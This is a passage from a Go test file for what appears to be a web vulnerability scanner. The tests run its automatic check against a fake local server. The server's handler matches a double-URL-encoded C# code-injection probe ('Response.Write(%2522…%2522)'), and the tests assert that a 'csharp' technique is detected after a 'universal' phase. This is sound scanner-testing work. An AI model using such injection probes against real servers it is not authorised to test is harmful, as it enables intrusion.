			atomic.AddInt32(&csharpHits, 1)
			if m := regexp.MustCompile(`Response\.Write\(%2522([a-z0-9]+)%2522\)`).FindStringSubmatch(req); m != nil {
				return "200 OK", "", m[1], false
			}
		}
		atomic.AddInt32(&universalHits, 1)
		return "404 Not Found", "", "", false
	})
	defer stop()

	// Standalone uses the FULL candidate list (not the --auto head). Sanity: that
	// should be > 50 universal requests before csharp kicks in.
	base := nemesOptions{basePath: "/", dots: 8, maxSegment: 260}
	res, tech := nemesCheckAuto(&httpStats{}, "http://"+addr+"/", base)
	if !res.vulnerable || tech != "csharp" {
		t.Fatalf("expected csharp hit, got tech=%q vuln=%v", tech, res.vulnerable)
	}
	if int(atomic.LoadInt32(&universalHits)) < 10 {
		t.Errorf("universal phase barely ran: %d requests", universalHits)
	}
	if atomic.LoadInt32(&csharpHits) < 1 {
		t.Errorf("csharp phase never ran: %d requests", csharpHits)
	}
}

func TestNemesCheckAutoReturnsEmptyTechniqueWhenMiss(t *testing.T) {
	addr, stop := startNemesFakeServer(t, func(_ string, _ map[string]string) (string, string, string, bool) {
		return "404 Not Found", "", "", false
	})
	defer stop()
	base := nemesOptions{basePath: "/", dots: 8, maxSegment: 260}
	res, tech := nemesCheckAuto(&httpStats{}, "http://"+addr+"/", base)
	if res.vulnerable {
		t.Fatal("not vulnerable, should return false")
	}
	if tech != "" {
		t.Errorf("miss should give empty technique, got %q", tech)
	}
}
